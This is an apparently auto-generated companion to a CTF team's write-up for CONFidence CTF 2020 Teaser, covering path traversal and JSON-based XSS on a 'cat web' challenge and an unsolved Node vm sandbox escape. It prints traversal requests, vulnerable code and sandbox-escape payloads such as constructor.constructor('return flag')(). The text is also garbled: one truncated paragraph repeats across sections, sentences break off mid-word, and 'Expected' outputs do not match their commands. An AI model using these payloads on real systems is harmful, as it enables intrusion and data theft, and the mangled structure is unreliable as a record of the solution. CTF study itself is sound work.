# CONFidence CTF 2020 Teaser

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-44E1812C0BF1C092`
> Repository: balsn/ctf_writeup
> Original path: 20200314-confidencectf2020teaser/README.md
> Source: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20200314-confidencectf2020teaser/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** 20200314 Confidencectf 2020 Teaser
**Difficulty:** 

## Description

The server uses AJAX APIs to render the website content. The API endpoint is like this: Let's quickly fuzz a little bit: So the flag.txt is in the templates directory. Also, the response contains access-control-allow-origin: * which allows cross-origin read. Next, there is a XSS bot on the index page. We have to find a XSS point. The /cats?kind= API will return the raw error message in JSON without encoding the HTML. However, the content-type header is application/json. We can't do much here. Instead we have to take advantages of the AJAX in the index page By overwriting the JSON status and using \u0022 to encode the ", we can trigger a XSS. We have a XSS now, but how do we read the flag? Th

## Concept

The server uses AJAX APIs to render the website content. The API endpoint is like this: Let's quickly fuzz a little bit: So the flag.txt is in the templates directory. Also, the response contains access-control-allow-origin: * which allows cross-origin read. Next, there is a XSS bot on the index page. We have to find a XSS point. The /cats?kind= API will return the raw error message in JSON without encoding the HTML. However, the content-type header is application/json. We can't do much here. Instead we have to take advantages of the AJAX in the index page By overwriting the JSON status and using \u0022 to encode the ", we can trigger a XSS. We have a XSS now, but how do we read the flag? Th

## Objective

Reproduce the documented solution for CONFidence CTF 2020 Teaser and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- cat web
- cat web (command 2)
- cat web (command 3)
- Temple JS (unsolved)

## Tools

file

## Phases

### analysis: cat web

The server uses AJAX APIs to render the website content. The API endpoint is like this: Let's quickly fuzz a little bit: So the flag.txt is in the templates directory. Also, the response contains access-control-allow-origin: * which allows cross-origin read. Next, there is a XSS bot on the index page. We have to find a XSS point. The /cats?kind= API will return the raw error message in JSON without encoding the HTML. However, the content-type header is application/json. We can't do much here. In

```bash
/cats?kind=black

{"status": "ok", "content": ["il_570xN.1285759626_8j8m.jpg", "24.jpg", "2468b5d0-67e8-4d77-9bbb-87a656c8087a-large3x4_Untitledcollage.jpg"]}
```

**Expected:** http://catweb.zajebistyc.tf/cats?kind=hi

{"status": "error", "content": "h1 could not be found"}

### analysis: cat web (command 2)

The server uses AJAX APIs to render the website content. The API endpoint is like this: Let's quickly fuzz a little bit: So the flag.txt is in the templates directory. Also, the response contains access-control-allow-origin: * which allows cross-origin read. Next, there is a XSS bot on the index page. We have to find a XSS point. The /cats?kind= API will return the raw error message in JSON without encoding the HTML. However, the content-type header is application/json. We can't do much here. In

```bash
/cats?kind=black/../../

{"status": "ok", "content": ["prestart.sh", "uwsgi.ini", "main.py", "templates", "static", "app.py"]}

/cats?kind=black/../../templates

{"status": "ok", "content": ["report.html", "index.html", "flag.txt"]}
```

**Expected:** http://catweb.zajebistyc.tf/cats?kind=hi

{"status": "error", "content": "h1 could not be found"}

### analysis: cat web (command 3)

The server uses AJAX APIs to render the website content. The API endpoint is like this: Let's quickly fuzz a little bit: So the flag.txt is in the templates directory. Also, the response contains access-control-allow-origin: * which allows cross-origin read. Next, there is a XSS bot on the index page. We have to find a XSS point. The /cats?kind= API will return the raw error message in JSON without encoding the HTML. However, the content-type header is application/json. We can't do much here. In

```javascript
function getNewCats(kind) {                                                     
  $.getJSON('http://catweb.zajebistyc.tf/cats?kind='+kind, function(data) {
      if(data.status != 'ok')
      { 
      return;
      } 
      $('#cats_container').empty();
      cats = data.content;
      cats.forEach(function(cat) {
        var newDiv = document.createElement('div');
        newDiv.innerHTML = '';
        $('#cats_container').append(newDiv);
        }); 
      }); 

}

$(document).ready(function() {
    $('#cat_select').change(function() {
        var kind = $(this).val();
        history.pushState({}, '', '?'+kind)
        getNewCats(kind);
        });
    var kind = window.location.search.substring(1);
    if(kind == "")
    {
    kind = 'black';
    }
    getNewCats(kind);
});
```

**Expected:** http://catweb.zajebistyc.tf/cats?kind=hi

{"status": "error", "content": "h1 could not be found"}

### exploitation: Temple JS (unsolved)

Written by bookgin The server code: Basically we need to read flag in the sandbox with limited characters. To escape the sandbox, we follow this article to access the object outside of the sandbox. However, . is not allowed. We need to either create . based on those limited chracters, or use other syntax to access the attributes. First, we will need eval() to create .. In javascript we can use Function to achieve eval: However, in the end I didn't manage to solve this challenge because I'm a jav

```javascript
const express = require("express")
const fs = require("fs")
const vm = require("vm")
const watchdog = require("./watchdog");

global.flag = fs.readFileSync("flag").toString()
const source = fs.readFileSync(__filename).toString()
const help = "There is no help on the way."

const app = express()
const port = 3000

app.use(express.json())
app.use('/', express.static('public'))

app.post('/repl', (req, res) => {
    let sandbox = vm.createContext({par: (v => `(${v})`), source, help})
    let validInput = /^[a-zA-Z0-9 ${}`]+$/g
    
    let command = req.body['cmd']
    
    console.log(`${req.ip}> ${command}`)

    let response;

    try {
        if(validInput.test(command))
        {    
            let watch = watchdog.schedule()
            try {
                response = vm.runInContext(command, sandbox, {
                    timeout: 300,
                    displayErrors: false
                });
            } finally {
                watchdog.stop(watch)
            }
        } else
            throw new Error("Invalid input.")
    } catch(ex)
    {
        response = ex.toString()
    }

    console.log(`${req.ip}< ${response}`)
    res.send(JSON.stringify({"response": response}))
})

console.log(`Listening on :${port}...`)
app.listen(port, '0.0.0.0')
```

**Expected:** constructor.constructor('return flag')()
...
{var dot} {Function`x ${`for ${par`dot of help`} { } return dot`}` ``} {Function`x ${`return constructor${dot}constructor`}` `` `return flag` ``}

### exploitation: Temple JS (unsolved) (command 2)

Written by bookgin The server code: Basically we need to read flag in the sandbox with limited characters. To escape the sandbox, we follow this article to access the object outside of the sandbox. However, . is not allowed. We need to either create . based on those limited chracters, or use other syntax to access the attributes. First, we will need eval() to create .. In javascript we can use Function to achieve eval: However, in the end I didn't manage to solve this challenge because I'm a jav

Documented artifact:
# eval
> Function`return 123``foo`
123

# double evaluation
> Function` foo${`return ${1+1}`}`` `
2

**Expected:** constructor.constructor('return flag')()
...
{var dot} {Function`x ${`for ${par`dot of help`} { } return dot`}` ``} {Function`x ${`return constructor${dot}constructor`}` `` `return flag` ``}

### exploitation: Temple JS (unsolved) (command 3)

Written by bookgin The server code: Basically we need to read flag in the sandbox with limited characters. To escape the sandbox, we follow this article to access the object outside of the sandbox. However, . is not allowed. We need to either create . based on those limited chracters, or use other syntax to access the attributes. First, we will need eval() to create .. In javascript we can use Function to achieve eval: However, in the end I didn't manage to solve this challenge because I'm a jav

Documented artifact:
Function`a${`return constructor`}{constructor}` `${constructor}` `return flag` ``

**Expected:** constructor.constructor('return flag')()
...
{var dot} {Function`x ${`for ${par`dot of help`} { } return dot`}` ``} {Function`x ${`return constructor${dot}constructor`}` `` `return flag` ``}

## Failed Approaches / Negative Results

- XSS through localhost to RCE via Flask debug page: However the Flask debug is not enabled on localhost, and Flask console is protected by PIN.

## Source

- Repository: `balsn/ctf_writeup`
- Path: `20200314-confidencectf2020teaser/README.md`
- Commit: `f9d99dc0f446376cb8a4882d09d80a37c8fa79cf`
- URL: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20200314-confidencectf2020teaser/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
